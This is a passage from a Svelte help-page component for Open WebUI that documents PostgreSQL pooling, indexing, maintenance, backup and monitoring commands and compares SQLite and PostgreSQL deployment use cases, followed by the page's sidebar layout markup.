    "pool_timeout": 30,         # Wait 30s for connection
    "pool_recycle": 3600,       # Recycle connections every 1h
    "pool_pre_ping": True       # Test connection before use
}
\`\`\`

**Indexes (Speed up queries):**
\`\`\`sql
-- User lookups
CREATE INDEX idx_users_email ON users(email);

-- Conversation history
CREATE INDEX idx_messages_user_created ON messages(user_id, created_at DESC);

-- Document search
CREATE INDEX idx_documents_user ON documents(user_id);
\`\`\`

**Vacuum (Reclaim space):**
\`\`\`bash
# Weekly maintenance
docker exec postgres psql -U webui -d openwebui -c "VACUUM ANALYZE;"
\`\`\`

**Backup:**
\`\`\`bash
# Daily backup
docker exec postgres pg_dump -U webui openwebui | \\
  gzip > /u01/backups/openwebui_\$(date +%Y%m%d).sql.gz
\`\`\``
						},
						{
							name: 'PostgreSQL Monitoring',
							desc: `**Check Connection Count:**
\`\`\`sql
SELECT count(*) FROM pg_stat_activity
WHERE datname = 'openwebui';
\`\`\`

**Slow Queries:**
\`\`\`sql
SELECT query, mean_exec_time, calls
FROM pg_stat_statements
ORDER BY mean_exec_time DESC
LIMIT 10;
\`\`\`

**Database Size:**
\`\`\`sql
SELECT pg_size_pretty(pg_database_size('openwebui'));
\`\`\`

**Table Sizes:**
\`\`\`sql
SELECT
    schemaname,
    tablename,
    pg_size_pretty(pg_total_relation_size(schemaname||'.'||tablename)) AS size
FROM pg_tables
WHERE schemaname = 'public'
ORDER BY pg_total_relation_size(schemaname||'.'||tablename) DESC;
\`\`\`

**Alerts:**
- Database > 80% disk → add storage
- Connections > 80% pool_size → increase pool_size
- Slow queries > 5s → add indexes`
						}
					]
				},
				{
					title: '📋 Use Cases',
					items: [
						{
							name: 'Use Case 1: Personal Use (SQLite)',
							desc: `**Scenario:**
Individual developer using Open WebUI for coding assistant.

**Requirements:**
- 1 user
- ~1000 messages/month
- ~100 MB database

**Configuration:**
- Database: SQLite (default)
- Backup: Daily cron job (copy .db file)
- Retention: 30 days

**Cost:**
- Storage: ~100 MB
- Backup storage: 100 MB x 30 days = 3 GB

**Advantages:**
✅ Zero setup
✅ Fast (local file)
✅ Simple backups`
						},
						{
							name: 'Use Case 2: Small Team (SQLite + WAL)',
							desc: `**Scenario:**
Startup team (10 users) sharing Open WebUI.

**Requirements:**
- 10 concurrent users
- ~10K messages/month
- ~500 MB database

**Configuration:**
- Database: SQLite with WAL mode
- Backup: Daily automated (2 AM)
- Monitoring: Check DB size weekly

**Performance:**
- WAL mode enables concurrent reads
- Most queries < 100ms
- Occasional write locks (acceptable for small team)

**When to migrate:**
- If DB > 1 GB
- If users complain about slowness
- If need multi-server deployment`
						},
						{
							name: 'Use Case 3: Enterprise (PostgreSQL)',
							desc: `**Scenario:**
200 employees using Open WebUI for company-wide AI assistant.

**Requirements:**
- 200 concurrent users
- ~500K messages/month
- ~20 GB database
- High availability (99.9% uptime)

**Configuration:**
- Database: PostgreSQL 16
- Replication: Primary + 2 replicas (read scaling)
- Backup: pg_dump daily + WAL archiving (PITR)
- Monitoring: Prometheus + Grafana

**Architecture:**
\`\`\`
Open WebUI (3 instances, load balanced)
    ↓
pgBouncer (connection pooling)
    ↓
PostgreSQL Primary (writes)
    ↓ replication
PostgreSQL Replica 1 (reads)
PostgreSQL Replica 2 (reads)
\`\`\`

**Cost:**
- PostgreSQL: 4 vCPU, 16 GB RAM x 3 = $300/month
- Storage: 100 GB SSD = $10/month
- Backups: 500 GB (30 days retention) = $25/month
- **Total: $335/month**

vs

- SQLite: Would crash (can't handle 200 users)

**Advantages:**
✅ Handles high concurrency
✅ Scales horizontally (add replicas)
✅ ACID compliance
✅ Point-in-time recovery (PITR)`
						}
					]
				}
			]
		}
	};
</script>

<!-- Layout: Sidebar + Main Content -->
<div class="flex flex-col h-full">
	<!-- Header -->
	<div class="mb-4">
		<div class="flex items-center gap-2 mb-2">
			<div class="text-2xl">📚</div>
			<div>
				<div class="text-xl font-semibold dark:text-gray-100">Help & Documentation</div>
				<div class="text-xs text-gray-500 dark:text-gray-400">
					Hướng dẫn chi tiết về tất cả tính năng Open WebUI (Tiếng Việt)
				</div>
			</div>
		</div>
	</div>

	<!-- Content Layout: Sidebar + Main -->
	<div class="flex gap-4 flex-1 overflow-hidden">
		<!-- Sidebar Navigation -->
		<div class="w-64 flex-shrink-0 overflow-y-auto">
			<div class="space-y-1">
				{#each sections as section}
					<button
						on:click={() => (selectedSection = section.id)}
						class="w-full text-left px-3 py-2 rounded-lg transition-colors {selectedSection ===
						section.id
							? 'bg-blue-100 dark:bg-blue-900/30 text-blue-700 dark:text-blue-400'
							: 'hover:bg-gray-100 dark:hover:bg-gray-800 text-gray-700 dark:text-gray-300'}"
					>
						<div class="flex items-center gap-2">
							<span class="text-lg">{section.icon}</span>
							<span class="text-sm font-medium">{section.title}</span>
						</div>
					</button>
				{/each}
			</div>
		</div>

		<!-- Main Content Area -->
		<div class="flex-1 overflow-y-auto">
			<div class="max-w-4xl">
				{#if helpContent[selectedSection]}
					<div class="space-y-6">
						<!-- Title -->
						<div>
							<h2 class="text-2xl font-bold mb-2 dark:text-gray-100">
								{helpContent[selectedSection].title}
							</h2>
							<p class="text-gray-600 dark:text-gray-400">
								{helpContent[selectedSection].description}
							</p>
						</div>

						<!-- Sections -->
						{#each helpContent[selectedSection].sections as section}
							<div
								class="bg-white dark:bg-gray-800 rounded-lg border border-gray-200 dark:border-gray-700 p-4"
							>
								<h3 class="text-lg font-semibold mb-3 dark:text-gray-100">{section.title}</h3>
								{#if section.content}
									<div class="text-gray-700 dark:text-gray-300 leading-relaxed whitespace-pre-line">
										{section.content}
									</div>
								{/if}
								{#if section.items}
									<div class="space-y-3">
										{#each section.items as item}
											<div class="border-l-4 border-blue-500 pl-3">
												<div class="font-medium text-gray-900 dark:text-gray-100">
													{item.name}
												</div>
												<div
													class="text-sm text-gray-600 dark:text-gray-400 mt-1 whitespace-pre-line"
												>
													{item.desc}
												</div>
											</div>
										{/each}
									</div>
								{/if}
							</div>
						{/each}
					</div>
				{/if}
			</div>
		</div>
	</div>
</div>
